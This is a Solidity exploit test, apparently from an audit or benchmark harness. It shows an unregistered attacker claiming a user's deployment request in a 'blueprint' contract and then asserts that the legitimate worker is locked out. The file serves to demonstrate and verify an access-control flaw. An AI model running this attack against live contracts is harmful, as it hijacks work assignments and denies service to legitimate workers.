// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address attacker = address(0xA77AC);
        address legitWorker = workerAddress;

        // Register a legitimate worker.
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Create two fresh deployment requests as a normal user.
        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        vm.startPrank(user);
        bytes32 rid1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal1", "https://example.com");
        bytes32 rid2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "https://example.com");
        vm.stopPrank();

        // Before attack: legitimate worker can claim a fresh request.
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attack: unregistered attacker claims the second request at zero cost.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        (, address assigned) = blueprint.requestDeploymentStatus(rid2);
        assertEq(assigned, attacker, "attacker was not assigned as worker");

        // After attack: legitimate worker cannot claim the fresh request.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        assertFalse(okAfter, "legit worker still able to claim attacked request");
    }
}
